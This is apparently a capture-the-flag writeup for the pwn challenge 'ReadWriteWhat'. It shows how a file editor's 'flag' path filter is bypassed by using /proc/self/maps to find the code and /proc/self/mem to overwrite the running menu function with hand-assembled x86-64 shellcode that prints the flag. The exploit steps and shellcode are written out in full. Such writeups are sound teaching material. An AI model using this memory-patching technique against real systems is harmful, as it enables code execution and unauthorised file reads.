---
title: "Abusing /proc/self/mem | BSides Algiers 2k26 ReadWriteWhat writeup"
summary: "A tiny editor that can read and write any file except flag.txt. I write to /proc/self/mem to patch the running code itself and read the flag."
comment: "Banning flag.txt means nothing if you can write to /proc/self/mem. Rewriting the running code itself feels good every single time."
---

A writeup for "ReadWriteWhat", a pwn challenge from BSides Algiers 2k26 CTF. It uses the fact that `/proc/self/mem` lets you write even to read-only pages.

> A tiny file editor. View any file, edit any file.
> Except the flag, of course.
>
> The flag is in `flag.txt`.

- Target: `nc pwn-readwritewhat.challenges.bsides.shellmates.club 11411`
- Files: `chall` (x86-64 ELF, PIE) and `main.c`
- Tags: pwn, procfs, shellcode
- Flag: `shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}`

## First look

The menu is "1. View a file", "2. Edit a file", "3. Quit". Both options ask for a path, an offset, and a size (or hex data).

```c
static int open_file(int flags) {
    char path[128];
    read_line("Path: ", path, sizeof(path));
    if (strstr(path, "flag")) {            // this is the only check
        puts("Nope, not that one.");
        return -1;
    }
    int fd = open(path, flags);
    ...
}

static void edit_file(void) {
    ...
    int fd = open_file(O_WRONLY);
    unsigned long off = read_num("Offset: ");
    read_line("Data (hex): ", hex, sizeof(hex));
    ...
    lseek(fd, off, SEEK_SET);
    ssize_t w = write(fd, data, n);        // write any bytes at any position
    ...
}

int main(void) {
    ...
    for (;;) {
        menu();                            // called on every loop iteration
        switch (read_num("> ")) { ... }
    }
}
```

## The bug

There is no memory corruption. The design itself is the bug: "you can read and write any path that does not contain the string `flag`."

Linux has `/proc/self/mem`, which exposes a process's own memory as a file. A `write` to it **ignores page protections** (it can write even to read-only code pages; this is the same path a debugger uses to set breakpoints). In other words, we can overwrite our own running code.

## Exploitation

### 1. Find where the binary is mapped

It is PIE, so addresses change every run. Using "View" on `/proc/self/maps` shows the process's memory map.

```plain
5603989b2000-5603989b3000 r--p 00000000 00:22 34   /home/ctf/chall
5603989b3000-5603989b4000 r-xp 00001000 00:22 34   /home/ctf/chall
...
```

The start address on the first line (`0x5603989b2000`) is the binary's base.

### 2. Pick a function to overwrite

The best target is code that always runs after the write. I chose `menu`, which the `main` loop calls every time.

```plain
$ nm -n chall | grep -E ' t (menu)| T main'
000000000000175f t menu
00000000000017a6 T main
```

`menu` starts at `0x175f` and is 0x47 (71) bytes long.

### 3. Build the shellcode

I hand-assembled `open("flag.txt") → read → write(1) → exit` (72 bytes). The string `flag.txt` sits at the end of the code and is referenced with `lea rdi,[rip+0x38]`. The path check only applies to the `Path:` input, so the `flag` inside the shellcode is not blocked.

```python
sc = bytes.fromhex(
    "488d3d38000000"     # lea rdi,[rip+0x38]   → "flag.txt"
    "31f6"               # xor esi,esi          → O_RDONLY
    "b802000000" "0f05"  # mov eax,2 ; syscall  → open
    "89c7"               # mov edi,eax          → fd
    "4881ec00010000"     # sub rsp,0x100
    "4889e6"             # mov rsi,rsp          → read buffer
    "ba00010000"         # mov edx,0x100
    "31c0" "0f05"        # xor eax,eax ; syscall → read
    "89c2"               # mov edx,eax          → bytes read
    "bf01000000"         # mov edi,1
    "4889e6"             # mov rsi,rsp
    "b801000000" "0f05"  # mov eax,1 ; syscall  → write
    "31ff" "b83c000000" "0f05"   # exit(0)
) + b"flag.txt\x00"
```

72 bytes is 1 byte longer than `menu`, so it clobbers the first byte of `main`. The start of `main` (its entry instruction) never runs again, so this is fine.

### 4. Write it

Use "Edit" with these inputs:

- Path: `/proc/self/mem`
- Offset: base + `0x175f` (it uses `strtoul`, so decimal or hex both work)
- Data (hex): the hex of the shellcode above

After `Wrote 72 bytes.`, the shellcode runs as soon as the loop calls `menu()`.

## Result

```plain
base 0x5603989b2000
Wrote 72 bytes.
shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}
```

## Takeaways

- `/proc/self/maps` reveals addresses, and `/proc/self/mem` lets you write. On Linux, "read and write any file" means "read and write any memory."
- Writes to `/proc/self/mem` succeed even when the page is write-protected.
- Blocking dangerous things by string matching is useless if the same thing can be done through another path (here, memory).
